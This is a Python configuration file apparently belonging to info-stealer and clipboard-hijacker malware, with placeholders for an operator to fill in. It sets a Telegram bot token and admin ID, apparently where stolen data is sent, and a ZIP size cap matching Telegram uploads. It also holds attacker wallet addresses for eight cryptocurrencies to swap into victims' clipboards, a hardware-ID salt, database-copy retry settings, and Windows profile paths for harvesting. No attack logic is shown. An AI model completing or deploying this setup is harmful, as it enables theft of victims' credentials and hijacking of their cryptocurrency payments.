# config.py
import os

BOT_TOKEN = "PUT_YOUR_TOKEN_HERE"
ADMIN_ID = 123456789
LOG_TOPIC_ID = None

INTERVAL_MIN = 10
ZIP_LIMIT = 49 * 1024 * 1024
HWID_SALT = "he_built_me"

CLIP_ADDRS = {
    "BTC": "bc1qputyourbtcaddresshere",
    "ETH": "0xPutYourEthAddressHere",
    "TRX": "TPutYourTronAddressHere",
    "SOL": "PutYourSolanaAddressHere",
    "TON": "PutYourTonAddressHere",
    "LTC": "PutYourLtcAddressHere",
    "DOGE": "DPutYourDogeAddressHere",
    "XMR": "4PutYourMoneroAddressHere",
}

DB_COPY_RETRIES = 5
DB_COPY_DELAY = 0.3

# пути профилей
LOCAL = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")
